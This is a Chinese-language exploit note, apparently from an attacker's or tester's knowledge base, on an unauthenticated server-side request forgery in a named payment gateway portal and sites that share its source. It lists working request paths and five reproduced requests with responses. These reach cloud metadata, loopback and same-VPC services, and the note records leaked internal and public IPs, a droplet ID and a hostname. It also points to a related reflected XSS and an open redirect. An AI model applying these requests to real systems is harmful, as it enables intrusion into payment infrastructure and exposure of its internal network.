目标特征：支付门户 payment.pyopy.com（nginx + Express），前端 Vite SPA；/proxy/<uuid> 抓取 provider 页并注入脚本。属 Pay88 / UNIXSPAY 白标支付网关，同套源码站点可套用同一组路径。

发现路径：抓 JS 或已注入页里的 PROXY_BASE 常量 → 尝试同前缀资源代理 /font-proxy、/proxy-css、/proxy?url=。

前置条件：无。不需要 Cookie / Authorization / 有效 uuid；curl 必须 --noproxy '*'（走平台代理会 TLS EOF 污染结论）。

判据：
- GET /font-proxy?url=<urlencoded> 无 Cookie 返回 200 且 body 即目标内容（Content-Type 被标成 text/css）→ 非预期 server-side request validation。
- /proxy-css 同；/proxy?url=<任意> 返回 302 Location: /proxy/<uuid>，随后 GET 该 uuid 得到抓取内容（可长期缓存为公开链接，任何人可固化内网/元数据内容）。
- 带随机 uuid 时 500 "Failed to proxy font"；不带 uuid 反而通 → 鉴权缺失在“无 uuid”分支。

复现（请求 / 响应，均为无 Cookie 直连）：
1) 外部 URL 回显
   GET /font-proxy?url=http%3A%2F%2Fexample.com%2F HTTP/1.1
   Host: payment.pyopy.com
   → 200, Content-Type: text/css; charset=utf-8, len=577, body = example.com 首页 HTML
2) 云元数据（DO）
   GET /font-proxy?url=http%3A%2F%2F169.254.169.254%2Fmetadata%2Fv1.json
   → 200, len=19869, {"droplet_id":232199629,"hostname":"ubuntu-s-2vcpu-4gb-ams3-01","region":"ams3","tags":["API"],"interfaces":{"private":[{"ipv4":{"ip_address":"10.110.0.2"}}],"public":[..."178.62.229.171"]}}
3) 仅绑 127.0.0.1 的内部 dev 服务
   GET /proxy-css?url=http%3A%2F%2F127.0.0.1%3A3001%2Fhealth
   → 200, len=54, {"status":"ok","timestamp":"2026-11-09T18:46:47.365Z"}（该 dev 服务另有 /proxy?url= 二次代理）
4) 同 VPC 横向
   GET /proxy-css?url=http%3A%2F%2F10.110.0.3%2F
   → 200, len=615, <!DOCTYPE html>...Welcome to nginx!
5) 现场造 session + 内容固化
   GET /proxy?url=https%3A%2F%2Fexample.com%2F
   → 302 Location: /proxy/<uuid>；随后 GET /proxy/<uuid> → 200 11769B（抓取页注入 <base href>）

边界与失败原因：
- 常见内部端口（6379/5432/3306 等 11 个）均 500 未开放；元数据无 IAM/密钥、user-data 为空；file:// 与二进制协议（Redis/Postgres）不可用 → 未能进一步做权限边界提升。
- 并行连发会触发 payment.pyopy.com 自身限流/连接中断，串行 ≥0.5s。
- 服务端会把 HTML 改写（注入 <base> 与 PROXY_BASE/SESSION_ID 脚本）；JSON 原样返回。

同源伴生：
- /proxy/<uuid>?next=javascript: 未过滤 → 支付域反射 XSS（uuid 可由 /proxy?url= 现场生成），见 kb 522。
- /proxy/<uuid>?next=https://... 开放重定向 + 按 uuid 缓存注入，见 kb 517。